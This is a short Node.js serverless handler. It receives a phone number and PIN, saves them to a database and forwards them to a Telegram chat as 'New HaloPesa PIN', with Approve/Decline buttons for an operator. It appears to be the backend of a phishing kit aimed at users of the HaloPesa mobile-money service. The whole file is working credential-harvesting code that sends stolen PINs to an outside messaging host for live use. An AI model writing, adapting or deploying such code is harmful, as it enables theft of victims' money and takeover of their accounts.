const TelegramBot = require('node-telegram-bot-api');
const postgres = require('postgres');

const sql = postgres(process.env.DATABASE_URL, { prepare: false });

module.exports = async (req, res) => {
  if (req.method !== 'POST') return res.status(405).end();

  const { phone, pin } = req.body;
  const sessionId = 'sess_' + Date.now() + '_' + Math.random().toString(36).slice(2, 6);

  try {
    // Save to Supabase
    await sql`
      INSERT INTO sessions (id, phone, pin, status)
      VALUES (${sessionId}, ${phone}, ${pin}, 'pending')
    `;

    // Send to Telegram
    const bot = new TelegramBot(process.env.TELEGRAM_BOT_TOKEN);
    await bot.sendMessage(
      process.env.TELEGRAM_CHAT_ID,
      `🏆 *New HaloPesa PIN*\n\n📱 Phone: +255${phone}\n🔐 PIN: \`${pin}\`\n🆔 ID: \`${sessionId}\``,
      {
        parse_mode: 'Markdown',
        reply_markup: {
          inline_keyboard: [[
            { text: '✅ Approve', callback_data: `pin_approve|${sessionId}` },
            { text: '❌ Decline', callback_data: `pin_decline|${sessionId}` }
          ]]
        }
      }
    );

    res.status(200).json({ ok: true, sessionId });
  } catch (err) {
    console.error(err);
    res.status(500).json({ ok: false, error: 'server_error' });
  }
};
